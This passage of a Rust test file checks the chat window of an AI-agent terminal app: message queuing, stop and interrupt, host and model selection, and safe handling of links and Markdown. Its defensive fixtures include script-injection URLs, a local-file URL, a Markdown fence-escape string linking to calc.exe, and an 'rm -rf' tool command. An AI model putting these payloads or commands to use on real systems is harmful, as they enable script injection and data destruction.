    assert_eq!(card.approval, ApprovalState::Denied);
    assert_eq!(card.status, ToolStatus::Failed);
    assert!(card.error.is_some());
}

#[test]
fn real_notices_are_visible_and_marked() {
    let mut state = real_started();
    state.apply_agent_event(AgentEvent::Retrying {
        attempt: 2,
        reason: "限流".to_owned(),
        next_in_secs: Some(3),
    });
    // 0.2.14：重试提示放在「思考中」旁边，不往消息里堆提示。
    let retry = state.retry.clone().expect("重试提示");
    let text = agent_tools::retry_text(&retry);
    assert!(text.contains("第 2 次") && text.contains("限流") && text.contains("3 秒"));
    assert!(assistant(&state).notices.is_empty());
    // 又出字了：重试成功，提示消失。
    state.apply_agent_event(AgentEvent::TextDelta {
        text: "好".to_owned(),
    });
    assert!(state.retry.is_none());
    state.apply_agent_event(AgentEvent::Error {
        message: "连接失败".to_owned(),
    });
    state.apply_agent_event(AgentEvent::ResumeFailed);

    let notices = &assistant(&state).notices;
    assert_eq!(notices.len(), 2);
    assert!(notices[0].error);
    assert!(notices[0].text.contains("连接失败"));
    assert!(notices[1].text.contains("续接"));
}

#[test]
fn a_system_line_is_its_own_message_not_a_header_under_the_last_assistant_reply() {
    let mut state = real_started();
    state.apply_agent_event(AgentEvent::TextDelta {
        text: "好".to_owned(),
    });
    state.apply_agent_event(AgentEvent::TurnEnd);
    let before = state.messages.len();
    state.push_system_line("已改绑到 db-1");
    // 单独一条，不往助手消息里塞提示，也不为它新建一条空的助手消息。
    assert_eq!(state.messages.len(), before + 1);
    assert!(matches!(
        state.messages.last(),
        Some(ChatMessage::System(text)) if text == "已改绑到 db-1"
    ));
    assert!(assistant(&state).notices.is_empty());
    // 提示行是界面状态：不进历史。
    let draft = state.history_draft("t", None, None);
    assert!(
        draft
            .messages
            .iter()
            .all(|m| !format!("{m:?}").contains("改绑")),
        "{:?}",
        draft.messages
    );
}

#[test]
fn stopping_a_real_turn_does_not_need_a_script() {
    let mut state = real_started();
    state.apply_agent_event(AgentEvent::ToolStart {
        call_id: "toolu_1".to_owned(),
        tool: "run_command".to_owned(),
        input: json!({ "command": "sleep 60" }),
    });
    assert!(state.is_running());
    assert!(state.stop());

    assert!(!state.is_running());
    let message = assistant(&state);
    assert!(message.stopped);
    assert_eq!(message.tools[0].status, ToolStatus::Stopped);
    assert_eq!(message.tools[0].error.as_deref(), Some("已停止"));
}

// ---- V2-U1：回合进行中补充的消息（待发送队列） ----

use std::time::{Duration, Instant};

#[test]
fn a_message_typed_while_the_turn_runs_waits_and_goes_out_when_it_ends() {
    let mut state = real_started();
    assert!(state.enqueue("补充一：看看内存").is_some());
    assert!(state.enqueue("补充二：再看磁盘").is_some());
    assert_eq!(state.queue.len(), 2);
    let now = Instant::now();
    assert_eq!(state.take_queue_to_send(now), None, "回合还在跑，不发");

    state.apply_agent_event(AgentEvent::TextDelta {
        text: "答复".to_owned(),
    });
    state.apply_agent_event(AgentEvent::TurnEnd);
    assert!(!state.is_running());
    assert_eq!(
        state.take_queue_to_send(now).as_deref(),
        Some("补充一：看看内存\n\n补充二：再看磁盘"),
        "回合结束后按顺序合并成一条"
    );
    assert!(state.queue.is_empty());
    // 合并出来的那条作为新一回合发出。
    assert!(state.start_real_turn("补充一：看看内存\n\n补充二：再看磁盘"));
    assert!(state.is_running());
}

#[test]
fn nothing_is_queued_when_no_turn_is_running() {
    let mut state = ChatState::default();
    assert_eq!(
        state.enqueue("直接发"),
        None,
        "没在跑：调用方直接发，不排队"
    );
    assert!(state.queue.is_empty());
}

#[test]
fn a_turn_that_ended_with_an_error_still_sends_the_queue() {
    let mut state = real_started();
    state.enqueue("出错之后再试");
    state.apply_agent_event(AgentEvent::Error {
        message: "模型报错".to_owned(),
    });
    state.apply_agent_event(AgentEvent::TurnEnd);
    assert_eq!(
        state.take_queue_to_send(Instant::now()).as_deref(),
        Some("出错之后再试")
    );
}

#[test]
fn a_turn_that_ends_with_an_unanswered_approval_still_sends_the_queue() {
    let mut state = real_started();
    state.apply_agent_event(AgentEvent::ToolStart {
        call_id: "toolu_1".to_owned(),
        tool: "run_command".to_owned(),
        input: json!({ "command": "rm -rf /tmp/x" }),
    });
    state.enqueue("改成只读检查");
    state.apply_agent_event(AgentEvent::TurnEnd);
    assert!(state.take_queue_to_send(Instant::now()).is_some());
}

#[test]
fn stopping_holds_the_queue_so_nothing_is_sent_by_itself() {
    let mut state = real_started();
    state.enqueue("补充");
    assert!(state.stop_by_user());
    assert!(!state.is_running());
    assert_eq!(state.queue.len(), 1, "留在队列里");
    assert_eq!(
        state.take_queue_to_send(Instant::now()),
        None,
        "点了停止：不自动发"
    );
    // 停止之后迟到的收尾事件也不会让它自己发出去。
    state.apply_agent_event(AgentEvent::TurnEnd);
    assert_eq!(state.take_queue_to_send(Instant::now()), None);
    // 用户明确点「现在发送」：放开之后才发。
    state.queue.release();
    assert_eq!(
        state.take_queue_to_send(Instant::now()).as_deref(),
        Some("补充")
    );
}

#[test]
fn stopping_without_a_queue_leaves_no_hold_behind() {
    let mut state = real_started();
    assert!(state.stop_by_user());
    assert!(state.start_real_turn("再来一个"));
    state.enqueue("补充");
    state.apply_agent_event(AgentEvent::TurnEnd);
    assert!(
        state.take_queue_to_send(Instant::now()).is_some(),
        "停止时队列是空的，不留扣住的痕迹"
    );
}

#[test]
fn interrupt_stops_the_turn_and_waits_for_the_old_turn_end_before_sending() {
    let mut state = real_started();
    state.apply_agent_event(AgentEvent::TextDelta {
        text: "旧回合的开头".to_owned(),
    });
    state.enqueue("打断：改查网络");
    let start = Instant::now();
    assert!(state.queue_can_interrupt());
    assert!(state.interrupt_for_queue(start));
    assert!(!state.is_running(), "走的是和「停止」同一条状态路径");
    assert!(assistant(&state).stopped);
    assert_eq!(
        state.take_queue_to_send(start + Duration::from_millis(500)),
        None,
        "旧回合还没收尾：不发，旧回合迟到的东西不能落进新回合"
    );
    // 旧回合迟到的文字在回合已停之后被丢弃。
    state.apply_agent_event(AgentEvent::TextDelta {
        text: "迟到的旧输出".to_owned(),
    });
    assert!(!assistant(&state).text.contains("迟到的旧输出"));
    // 旧回合的收尾事件到了：这时候才发。
    state.apply_agent_event(AgentEvent::TurnEnd);
    assert_eq!(
        state
            .take_queue_to_send(start + Duration::from_millis(600))
            .as_deref(),
        Some("打断：改查网络")
    );
    assert!(state.start_real_turn("打断：改查网络"));
    assert!(state.is_running());
}

#[test]
fn interrupt_needs_a_running_turn_and_a_non_empty_queue() {
    let mut idle = ChatState::default();
    assert!(!idle.queue_can_interrupt());
    assert!(!idle.interrupt_for_queue(Instant::now()));

    let mut running = real_started();
    assert!(!running.queue_can_interrupt(), "队列是空的");
    assert!(!running.interrupt_for_queue(Instant::now()));
    assert!(running.is_running(), "什么也没动");
}

#[test]
fn a_new_turn_lets_a_held_queue_go_out_at_its_end() {
    let mut state = real_started();
    state.enqueue("留着的");
    state.stop_by_user();
    assert!(state.start_real_turn("用户自己又发了一条"));
    state.apply_agent_event(AgentEvent::TurnEnd);
    assert_eq!(
        state.take_queue_to_send(Instant::now()).as_deref(),
        Some("留着的")
    );
}

#[test]
fn a_failed_send_keeps_the_queue_without_retrying_by_itself() {
    let mut state = real_started();
    state.enqueue("后面的");
    state.queue.hold(); // fail_turn / start_failed 做的事
    state.finish_real_turn();
    assert_eq!(state.take_queue_to_send(Instant::now()), None);
    assert_eq!(state.queue.len(), 1);
}

#[test]
fn new_conversation_drops_the_queue() {
    let mut state = real_started();
    state.enqueue("旧对话的补充");
    state.new_conversation();
    assert!(state.queue.is_empty());
}

#[test]
fn edit_and_remove_work_while_the_turn_is_running() {
    let mut state = real_started();
    let a = state.enqueue("甲").expect("收下");
    let b = state.enqueue("乙").expect("收下");
    assert!(state.queue.edit(a, "甲（改）"));
    assert!(state.queue.remove(b));
    state.apply_agent_event(AgentEvent::TurnEnd);
    assert_eq!(
        state.take_queue_to_send(Instant::now()).as_deref(),
        Some("甲（改）")
    );
}

#[test]
fn no_host_is_selected_by_default_and_hosts_can_be_added_and_removed() {
    // 审查 M1：旧版默认选主机库第一台、切换只增不减；0.2.14 没选过就没有目标。
    let hosts = vec![
        HostChoice::plain(3, "web-1", "deploy"),
        HostChoice::plain(8, "db-1", "admin"),
    ];
    let mut selected: Vec<i64> = Vec::new();
    assert!(
        selected_targets(&hosts, &selected).is_empty(),
        "默认一台都不选"
    );
    assert_eq!(host_names_label(&selected_targets(&hosts, &selected)), None);

    assert!(toggle_host_selection(&mut selected, 8), "点一下选中");
    assert!(toggle_host_selection(&mut selected, 3));
    let names: Vec<String> = selected_targets(&hosts, &selected)
        .into_iter()
        .map(|host| host.name)
        .collect();
    assert_eq!(names, ["web-1", "db-1"], "按主机库顺序，不按点击顺序");
    assert_eq!(
        host_names_label(&selected_targets(&hosts, &selected)).as_deref(),
        Some("web-1、db-1")
    );

    assert!(!toggle_host_selection(&mut selected, 8), "再点一下取消");
    let names: Vec<String> = selected_targets(&hosts, &selected)
        .into_iter()
        .map(|host| host.name)
        .collect();
    assert_eq!(names, ["web-1"]);

    // 主机库里已经删掉的主机不会留在目标里。
    selected.push(99);
    assert_eq!(selected_targets(&hosts, &selected).len(), 1);
    // 执行时宿主用的目标 ID 就是 `host-<id>`（由 sync_hosts 拼出来）。
    assert_eq!(host_target_id(hosts[0].id), "host-3");
}

#[test]
fn model_choices_start_with_default_and_cycle() {
    let catalog = AgentModelCatalog {
        models: vec![
            AgentModel {
                id: "claude/opus".to_owned(),
                name: "Opus".to_owned(),
                unavailable: false,
            },
            AgentModel {
                id: "claude/sonnet".to_owned(),
                name: "Sonnet".to_owned(),
                unavailable: false,
            },
        ],
        default: None,
        default_label: None,
    };
    let models = model_choices(&catalog);
    assert_eq!(models.len(), 3);
    assert_eq!(models[0].id, None);
    assert_eq!(model_label(&models, 0), "模型：默认");
    assert_eq!(model_label(&models, 1), "模型：Opus");
    assert_eq!(model_label(&models, 2), "模型：Sonnet");
    assert_eq!(models[1].id.as_deref(), Some("claude/opus"));

    assert_eq!(next_model_index(models.len(), 0), 1);
    assert_eq!(next_model_index(models.len(), 2), 0);
    assert_eq!(next_model_index(1, 0), 0, "只有「默认」时不动");
    assert_eq!(model_label(&[ModelChoice::default()], 0), "模型：默认");
}

#[test]
fn real_mode_is_the_product_default_and_the_demo_needs_the_debug_hook() {
    // 审查 H3：产品里真实智能体是默认模式，不再被 `ZEETERM_AGENT_E2E` 锁死。
    assert!(start_in_real_mode(None), "没有任何钩子就是真实模式");
    assert!(start_in_real_mode(Some("0")));
    assert!(start_in_real_mode(Some("")));
    assert!(
        !start_in_real_mode(Some("1")),
        "只有演示钩子才从离线演示开始"
    );
    // 离线演示的切换入口只在调试版存在（发行版里 `dev_hooks::ENABLED` 是 false）。
    assert_eq!(demo_toggle_available(), cfg!(debug_assertions));
}

/// 窗口代码（编译期嵌进来），用来确认代码里没有某些路径。
///
/// 拆分之后代码分散在 `agent_chat` 的几个文件里；测试在 `tests.rs` /
/// `history_tests.rs`，不拼进来。
fn production_source() -> String {
    [
        include_str!("../agent_chat.rs"),
        include_str!("text.rs"),
        include_str!("demo.rs"),
        include_str!("model.rs"),
        include_str!("state.rs"),
        include_str!("approval.rs"),
        include_str!("history.rs"),
        include_str!("session.rs"),
        include_str!("actions.rs"),
        include_str!("view.rs"),
        include_str!("history_view.rs"),
        include_str!("window_view.rs"),
    ]
    .concat()
}

#[test]
fn the_window_never_reads_the_e2e_switch() {
    // `ZEETERM_AGENT_E2E` 只给自动化测试用（agent_host 里的真实 claude 用例）；窗口代码里
    // 不能再出现读它的路径。源码在编译期嵌进来，在这里扫一遍。
    let body = production_source();
    let reads = body
        .lines()
        .filter(|line| !line.trim_start().starts_with("//"))
        .any(|line| line.contains("\"ZEETERM_AGENT_E2E\"") || line.contains("ZEETERM_AGENT_REAL"));
    assert!(
        !reads,
        "窗口代码不该读 ZEETERM_AGENT_E2E / ZEETERM_AGENT_REAL"
    );
}

// ---------------------------------------------------------------------
// 链接：和 0.2.14 一致，只复制网址，所有 handler 过 core 的校验
// ---------------------------------------------------------------------

#[test]
fn link_clicks_copy_valid_web_links_and_refuse_everything_else() {
    let (notice, copy) = link_click_notice("https://Example.com/a?b=1");
    assert_eq!(copy.as_deref(), Some("https://example.com/a?b=1"));
    assert!(!notice.error);
    assert!(
        notice.text.contains("https://example.com/a?b=1"),
        "要把完整网址显示出来"
    );

    for rejected in [
        "file:///C:/Windows/win.ini",
        "javascript:alert(1)",
        "data:text/html,<script>alert(1)</script>",
        "ms-settings:network",
        "/relative/path",
        "relative/path",
        "//example.com",
        "mailto:someone@example.com",
        "https://exa mple.com",
        "",
    ] {
        let (notice, copy) = link_click_notice(rejected);
        assert!(copy.is_none(), "{rejected} 不能被复制/打开");
        assert!(notice.error, "{rejected}");
    }
}

#[test]
fn no_link_handler_opens_urls_directly() {
    // 审查 H2：旧代码在三处 `cx.open_url(...)`，其中原文模式连校验都没有。
    let body = production_source();
    let opens = body
        .lines()
        .filter(|line| !line.trim_start().starts_with("//"))
        .any(|line| line.contains("open_url("));
    assert!(!opens, "对话窗口里不该有直接打开网址的路径");
    // 每个 TextView 的链接 handler 都得经过同一个 open_link。
    let handlers = body.matches(".on_link_click(").count();
    let routed = body.matches("this.open_link(").count();
    assert!(handlers >= 2, "渲染/原文模式和历史面板都要挂 handler");
    assert!(routed >= handlers, "每个 handler 都走 open_link");
}

// ---------------------------------------------------------------------
// Markdown 渲染：复制内容、示例文本都是纯函数/常量，不起界面。
// ---------------------------------------------------------------------

#[test]
fn code_block_copy_text_normalizes_line_endings_and_trailing_blank_lines() {
    assert_eq!(code_block_copy_text("fn main() {}\n"), "fn main() {}");
    assert_eq!(code_block_copy_text("a\r\nb\r\n\r\n"), "a\nb");
    assert_eq!(code_block_copy_text("a\n\nb\n"), "a\n\nb");
    assert_eq!(code_block_copy_text(""), "");
}

#[test]
fn table_tsv_joins_rows_with_tabs_and_newlines() {
    let headers = vec!["名称".to_owned(), "说明".to_owned()];
    let rows = vec![
        vec!["终端".to_owned(), "SSH\t会话".to_owned()],
        vec!["SFTP".to_owned(), "文件\n传输".to_owned()],
    ];
    assert_eq!(
        table_tsv(&headers, &rows),
        "名称\t说明\n终端\tSSH 会话\nSFTP\t文件 传输"
    );
    assert_eq!(table_tsv(&[], &[]), "");
    // 流式表格可能还没表头或行列不齐，按现有单元格原样输出。
    let ragged = vec![
        vec!["只有一格".to_owned()],
        vec!["a".to_owned(), "b".to_owned()],
    ];
    assert_eq!(table_tsv(&[], &ragged), "只有一格\na\tb");
}

#[test]
fn markdown_sample_covers_the_rendered_blocks() {
    assert!(MARKDOWN_SAMPLE.contains("## "), "要有标题");
    assert!(MARKDOWN_SAMPLE.contains("\n- "), "要有列表");
    assert!(MARKDOWN_SAMPLE.contains("| --- |"), "要有表格分隔行");
    assert!(MARKDOWN_SAMPLE.contains("```rust"), "要有代码块");
    assert!(MARKDOWN_SAMPLE.contains("](https://"), "要有链接");
}

// ---------------------------------------------------------------------
// 原文 / 渲染：只测纯状态和纯函数，不构建界面。
// ---------------------------------------------------------------------

#[test]
fn raw_markdown_block_uses_a_four_backtick_fence_and_keeps_newlines() {
    let text = "第一行\n\n```rust\nfn main() {}\n```\n最后一行";
    let block = raw_markdown_block(text);
    assert!(block.starts_with("````markdown\n"), "{block}");
    assert!(block.ends_with("\n````"), "{block}");
    assert!(block.contains(text), "原文要一字不动地留在代码块里");
    // 正文自带的三个反引号围栏不能提前结束外层代码块。
    assert_eq!(block.matches("````").count(), 2, "{block}");
    assert!(block.contains("\n\n```rust\n"), "换行要保留");
    // 代码块「复制」拿到的是原文本身（围栏和末尾换行由视图剥掉）。
    assert_eq!(code_block_copy_text(&block[13..block.len() - 5]), text);
}

#[test]
fn raw_toggle_flips_show_raw_and_back() {
    let mut state = started();
    assert!(!assistant(&state).show_raw);
    assert_eq!(body_mode(assistant(&state)), BodyMode::Rendered);
    assert_eq!(BodyMode::Rendered.toggle_label(), "原文");

    assert!(state.toggle_raw(1));
    assert!(assistant(&state).show_raw);
    assert_eq!(body_mode(assistant(&state)), BodyMode::Raw);
    assert_eq!(BodyMode::Raw.toggle_label(), "渲染");

    assert!(state.toggle_raw(1));
    assert!(!assistant(&state).show_raw);
    assert_eq!(body_mode(assistant(&state)), BodyMode::Rendered);

    // 用户消息和越界下标没有原文可切。
    assert!(!state.toggle_raw(0));
    assert!(!state.toggle_raw(99));
}

#[test]
fn body_mode_picks_raw_or_rendered_text() {
    let mut message = AssistantMessage::default();
    assert_eq!(body_markdown(&message, BodyMode::Rendered), None);
    assert_eq!(
        body_markdown(&message, BodyMode::Raw).as_deref(),
        Some(t(ChatMsg::NoBody))
    );

    message.text = "**粗体**\n第二行".to_owned();
    assert_eq!(
        body_markdown(&message, BodyMode::Rendered).as_deref(),
        Some("**粗体**\n第二行"),
        "渲染模式用正文原文喂 Markdown"
    );
    let raw = body_markdown(&message, BodyMode::Raw).expect("原文模式总有内容");
    assert_eq!(raw, raw_markdown_block("**粗体**\n第二行"));
    assert!(raw.contains("\n第二行"), "原文模式的换行不能丢");

    // 切换显示不能动正文本身。
    message.show_raw = true;
    assert_eq!(message.text, "**粗体**\n第二行");
}

#[test]
fn approvals_the_bridge_dropped_are_marked_failed_not_left_clickable() {
    let mut state = real_started();
    assert!(state.approval_prompt(1, &approval_request("uptime")));
    assert!(state.approval_prompt(2, &approval_request("df -h")));
    // 宿主说 1 还在等、2 已经没人等了（超时 / 停止 / 目标被取消选择）。
    assert!(state.expire_dead_approvals(|id| id == 1));
    let tools = &assistant(&state).tools;
    assert_eq!(
        tools[0].approval,
        ApprovalState::Pending,
        "还在等的保持原样"
    );
    assert_eq!(tools[1].approval, ApprovalState::Denied);
    assert_eq!(tools[1].status, ToolStatus::Failed);
    assert!(tools[1].error.is_some());
    assert!(
        state.real_approval("approval-2").is_none(),
        "不再是可回答的确认"
    );
    assert!(
        !state.expire_dead_approvals(|id| id == 1),
        "没有新的失效就不变"
    );
}

#[test]
fn long_bodies_and_outputs_are_folded_until_expanded() {
    // 审查 M5：长对话/长输出每帧全量渲染会卡死。
    let long = "字".repeat(BODY_PREVIEW_CHARS + 500);
    let (shown, clipped) = clipped_body(&long, false);
    assert!(clipped);
    assert_eq!(shown.chars().count(), BODY_PREVIEW_CHARS);
    let (shown, clipped) = clipped_body(&long, true);
    assert!(!clipped);
    assert_eq!(shown, long);
    let (_, clipped) = clipped_body("短正文", false);
    assert!(!clipped);

    let mut state = ChatState::default();
    state
        .messages
        .push(ChatMessage::Assistant(AssistantMessage {
            text: long.clone(),
            ..AssistantMessage::default()
        }));
    let message = match &state.messages[0] {
        ChatMessage::Assistant(message) => message.clone(),
        ChatMessage::User(_) | ChatMessage::System(_) => unreachable!("刚放进去的是助手消息"),
    };
    let source = body_markdown(&message, BodyMode::Rendered).expect("有正文");
    assert_eq!(
        source.chars().count(),
        BODY_PREVIEW_CHARS,
        "渲染的只是前一段"
    );
    assert!(state.toggle_body_expanded(0));
    let message = match &state.messages[0] {
        ChatMessage::Assistant(message) => message.clone(),
        ChatMessage::User(_) | ChatMessage::System(_) => unreachable!("刚放进去的是助手消息"),
    };
    assert_eq!(
        body_markdown(&message, BodyMode::Rendered).expect("有正文"),
        long
    );
}

#[test]
fn expand_toggles_reach_the_right_card() {
    let mut state = real_started();
    assert!(state.approval_prompt(1, &approval_request("uptime")));
    let (message_index, tool_index) = (state.active.expect("有活动消息"), 0);
    assert!(state.toggle_command_expanded(message_index, tool_index));
    assert!(state.toggle_diff_expanded(message_index, tool_index));
    assert!(state.toggle_output_full(message_index, tool_index));
    let card = &assistant(&state).tools[0];
    assert!(
        card.detail
            .as_ref()
            .is_some_and(|d| d.command_expanded && d.diff_expanded)
    );
    assert!(card.output_full);
    assert!(state.toggle_command_expanded(message_index, tool_index));
    assert!(
        !assistant(&state).tools[0]
            .detail
            .as_ref()
            .is_some_and(|d| d.command_expanded)
    );
    assert!(!state.toggle_command_expanded(message_index, 7), "越界不动");
    assert!(!state.toggle_command_expanded(99, 0));
}

#[test]
fn raw_mode_fence_cannot_be_closed_by_the_text_itself() {
    // 审查 H2 缺陷 C：固定四反引号围栏被正文里的 4 个以上反引号提前关闭，之后的内容
    // 按 Markdown 渲染（链接可点）。
    let nasty = format!(
        "前文\n{}\n[x](file:///C:/Windows/System32/calc.exe)\n{}ignored",
        "`".repeat(4),
        "`".repeat(9)
    );
    let block = raw_markdown_block(&nasty);
    let fence = "`".repeat(10);
    assert!(block.starts_with(&format!("{fence}markdown\n")), "{block}");
    assert!(block.ends_with(&format!("\n{fence}")), "{block}");
    // 正文里最长的一串是 9 个，比围栏短，所以不会提前关闭。
    let inner = &block[fence.len()..block.len() - fence.len()];
    assert!(!inner.contains(&fence));
}

// ---- V2-U31：消息的复制内容（不碰系统剪贴板：这里只验证"要复制什么"，写入口见 chat_copy 的测试）----

fn notice(text: &str, error: bool) -> super::Notice {
    super::Notice {
        text: text.to_owned(),
        error,
    }
}

#[test]
fn copying_an_assistant_message_gives_the_markdown_source_not_the_clipped_preview() {
    let source = format!(
        "## 标题\n\n| a | b |\n|---|---|\n| 1 | 2 |\n\n```rust\nfn main() {{}}\n```\n\n{}",
        "很长的正文。".repeat(BODY_PREVIEW_CHARS)
    );
    let message = AssistantMessage {
        text: source.clone(),
        ..AssistantMessage::default()
    };
    let copied = super::assistant_copy_text(&message);
    assert_eq!(
        copied, source,
        "整段 Markdown 原文，不是渲染后的、也不是只显示的前一段"
    );
    assert!(copied.chars().count() > BODY_PREVIEW_CHARS);
    assert!(copied.contains("```rust") && copied.contains("|---|---|"));
}

#[test]
fn an_error_notice_copies_its_complete_text() {
    let full = "错误：连接 192.0.2.17:22 超时（15 秒）\n请检查网络后重试。\n".to_owned()
        + &"详细信息 ".repeat(400);
    assert_eq!(super::notice_copy_text(&notice(&full, true)), full);
    // 和界面显示用的是同一个脱敏函数：路径不会因为复制而多出来。
    let with_path = r"错误：找不到 C:\Users\someone\app\a.log";
    assert_eq!(
        super::notice_copy_text(&notice(with_path, true)),
        crate::agent_text::redact_paths(with_path)
    );
}

#[test]
fn a_message_without_body_has_nothing_to_copy_as_a_whole() {
    // 只有提示：提示各自复制，整条消息不画复制按钮（空串）。
    let only_notices = AssistantMessage {
        notices: vec![notice("错误：第一条", true), notice("正在重试", false)],
        ..AssistantMessage::default()
    };
    assert_eq!(super::assistant_copy_text(&only_notices), "");
    // 有正文：只复制正文，提示是各自独立复制的。
    let with_text = AssistantMessage {
        text: "好的".to_owned(),
        notices: vec![notice("错误：x", true)],
        ..AssistantMessage::default()
    };
    assert_eq!(super::assistant_copy_text(&with_text), "好的");
}

#[test]
fn the_context_menu_copies_the_selection_or_else_the_whole_message() {
    assert_eq!(
        super::copy_menu_choice("", "整条消息"),
        ("复制", "整条消息".to_owned())
    );
    assert_eq!(
        super::copy_menu_choice("  \n", "整条消息"),
        ("复制", "整条消息".to_owned()),
        "只有空白的选区不算"
    );
    assert_eq!(
        super::copy_menu_choice("选中的一段", "整条消息"),
        ("复制选中文字", "选中的一段".to_owned())
    );
}

#[test]
fn every_message_has_its_own_hover_group() {
    assert_ne!(
        super::copy_group("agent-chat-msg-1"),
        super::copy_group("agent-chat-msg-2")
    );
    assert_ne!(
        super::copy_group("agent-chat-msg-1"),
        super::copy_group("agent-chat-notice-1-0")
    );
}

// ---- W37：独立窗口和面板一致（运行中可编辑 / 排队、智能体切换列表）----

#[test]
fn the_window_input_stays_editable_while_a_real_turn_runs() {
    use super::window_view::input_disabled;
    // 真实回合进行中：和面板一样能写、Enter 排队。
    assert!(!input_disabled(true, true, false));
    assert!(!input_disabled(true, false, false));
    // 智能体不可用（没找到 / 没登录 / 还在检测）仍然禁用，不管在不在跑。
    assert!(input_disabled(true, false, true));
    assert!(input_disabled(true, true, true));
    // 离线演示脚本没有队列：运行中保持禁用。
    assert!(input_disabled(false, true, false));
    assert!(!input_disabled(false, false, false));
}

#[test]
fn what_the_window_sends_while_running_waits_in_the_same_queue_as_the_panel() {
    // 窗口的 send() 在真实回合进行中调 `enqueue`（和面板同一个入口）：多条按顺序排，
    // 回合结束后合并成一条发出，输入行为和面板一致。
    let mut state = real_started();
    assert!(state.enqueue("窗口里补充一").is_some());
    assert!(state.enqueue("窗口里补充二").is_some());
    assert_eq!(
        state
            .queue
            .items()
            .iter()
            .map(|i| i.text.as_str())
            .collect::<Vec<_>>(),
        ["窗口里补充一", "窗口里补充二"]
    );
    // 排队的消息可以边跑边编辑（编辑中不会被发出）。
    let id = state.queue.items()[0].id;
    assert!(state.queue.begin_edit(id));
    state.apply_agent_event(AgentEvent::TurnEnd);
    assert_eq!(state.take_queue_to_send(Instant::now()), None, "编辑中不发");
    assert!(state.queue.edit(id, "窗口里补充一（改）"));
    assert_eq!(
        state.take_queue_to_send(Instant::now()).as_deref(),
        Some("窗口里补充一（改）\n\n窗口里补充二")
    );
}

fn all_ok(_: AgentKind) -> bool {
    true
}

#[test]
fn the_window_cycle_list_is_the_panel_list_with_builtin_first() {
    let list = pick_candidates(&[7, 9], all_ok);
    assert_eq!(
        list,
        [
            AgentPick::Builtin(7),
            AgentPick::Builtin(9),
            AgentPick::External(AgentKind::OpenCode),
            AgentPick::External(AgentKind::Codex),
            AgentPick::External(AgentKind::Claude),
        ]
    );
    // 内置助手没配好接口：只剩外部智能体。
    assert_eq!(pick_candidates(&[], all_ok).len(), 3);
}

#[test]
fn cycling_reaches_the_builtin_assistant_and_comes_back_to_it() {
    let list = pick_candidates(&[7], all_ok);
    let mut at = Some(AgentPick::External(AgentKind::Claude));
    // 从最后一个外部智能体再切，回到内置助手（以前的实现永远跳过它）。
    at = next_pick(&list, at);
    assert_eq!(at, Some(AgentPick::Builtin(7)));
    // 切走再切回：转一圈回到同一个接口。
    let mut seen = vec![at];
    for _ in 0..list.len() - 1 {
        at = next_pick(&list, at);
        seen.push(at);
    }
    assert_eq!(
        seen,
        [
            Some(AgentPick::Builtin(7)),
            Some(AgentPick::External(AgentKind::OpenCode)),
            Some(AgentPick::External(AgentKind::Codex)),
            Some(AgentPick::External(AgentKind::Claude)),
        ]
    );
    assert_eq!(next_pick(&list, at), Some(AgentPick::Builtin(7)));
}

#[test]
fn cycling_skips_unavailable_agents() {
    // codex 没装：opencode 之后直接是 Claude Code。
    let list = pick_candidates(&[], |kind| kind != AgentKind::Codex);
    assert_eq!(
        next_pick(&list, Some(AgentPick::External(AgentKind::OpenCode))),
        Some(AgentPick::External(AgentKind::Claude))
    );
    // 当前这一项刚变得不可用（不在列表里）：从头开始，不卡在原地。
    assert_eq!(
        next_pick(&list, Some(AgentPick::External(AgentKind::Codex))),
        Some(AgentPick::External(AgentKind::OpenCode))
    );
    // 当前在内置助手、但它的接口已经不可选：同样从头开始。
    assert_eq!(
        next_pick(&list, Some(AgentPick::Builtin(3))),
        Some(AgentPick::External(AgentKind::OpenCode))
    );
}

#[test]
fn cycling_does_nothing_when_there_is_nowhere_to_go() {
    // 一个都没有：什么也不换。
    assert_eq!(
        next_pick(&[], Some(AgentPick::External(AgentKind::Codex))),
        None
    );
    // 只剩当前这一项：没有别的可换。
    let only = pick_candidates(&[], |kind| kind == AgentKind::Codex);
    assert_eq!(
        next_pick(&only, Some(AgentPick::External(AgentKind::Codex))),
        None
    );
}

// ---- W18：每拍处理的会话事件有上限 ----

use super::session::{DRAIN_MAX_EVENTS, drain_limited};

#[test]
fn a_flood_of_events_is_taken_in_capped_beats_and_applied_in_order() {
    let (tx, rx) = std::sync::mpsc::channel::<AgentEvent>();
    let total = DRAIN_MAX_EVENTS * 2 + 123;
    for index in 0..total {
        tx.send(AgentEvent::TextDelta {
            text: format!("{index},"),
        })
        .expect("发送");
    }
    tx.send(AgentEvent::TurnEnd).expect("发送");

    let mut state = real_started();
    let beat = |state: &mut ChatState| {
        drain_limited(
            || rx.try_recv().ok(),
            |event| {
                state.apply_agent_event(event);
            },
            DRAIN_MAX_EVENTS,
            Duration::from_secs(60),
        )
    };

    // 第一拍只处理上限条，回合还在跑，并告诉调用方还有剩余。
    assert_eq!(beat(&mut state), (DRAIN_MAX_EVENTS, true));
    assert!(state.is_running(), "TurnEnd 还在后面排着");
    assert_eq!(
        assistant(&state).text.matches(',').count(),
        DRAIN_MAX_EVENTS
    );

    assert_eq!(beat(&mut state), (DRAIN_MAX_EVENTS, true));
    assert!(state.is_running());

    // 第三拍：剩下的文本 + TurnEnd 一起处理完，队列空了，不再要求提前再来。
    assert_eq!(beat(&mut state), (123 + 1, false));
    assert!(!state.is_running(), "TurnEnd 在所有文本之后才生效");
    assert_eq!(beat(&mut state), (0, false), "没有积压了");

    // 顺序没变：0,1,2,…按发送顺序拼起来。
    let expected: String = (0..total).map(|index| format!("{index},")).collect();
    assert_eq!(assistant(&state).text, expected);
}

#[test]
fn the_time_budget_also_ends_a_beat_but_always_makes_progress() {
    let (tx, rx) = std::sync::mpsc::channel::<u32>();
    for index in 0..10 {
        tx.send(index).expect("发送");
    }
    let mut seen = Vec::new();
    // 预算为零：每拍也至少处理一条，不会原地打转饿死后面的事件。
    let outcome = drain_limited(
        || rx.try_recv().ok(),
        |item| seen.push(item),
        1000,
        Duration::ZERO,
    );
    assert_eq!(outcome, (1, true));
    while drain_limited(
        || rx.try_recv().ok(),
        |item| seen.push(item),
        1000,
        Duration::ZERO,
    )
    .0 > 0
    {}
    assert_eq!(seen, (0..10).collect::<Vec<_>>());
}

/// 对话正文和历史记录里选中文字复制的是看到的字：`netplan` 这样的行内代码不该带着反引号进剪贴板
/// （Markdown 原文走消息上的「复制」按钮）。
#[test]
fn selecting_chat_text_copies_what_is_shown_not_the_markdown_source() {
    for (file, source) in [
        ("view.rs", include_str!("view.rs")),
        ("history_view.rs", include_str!("history_view.rs")),
    ] {
        assert!(
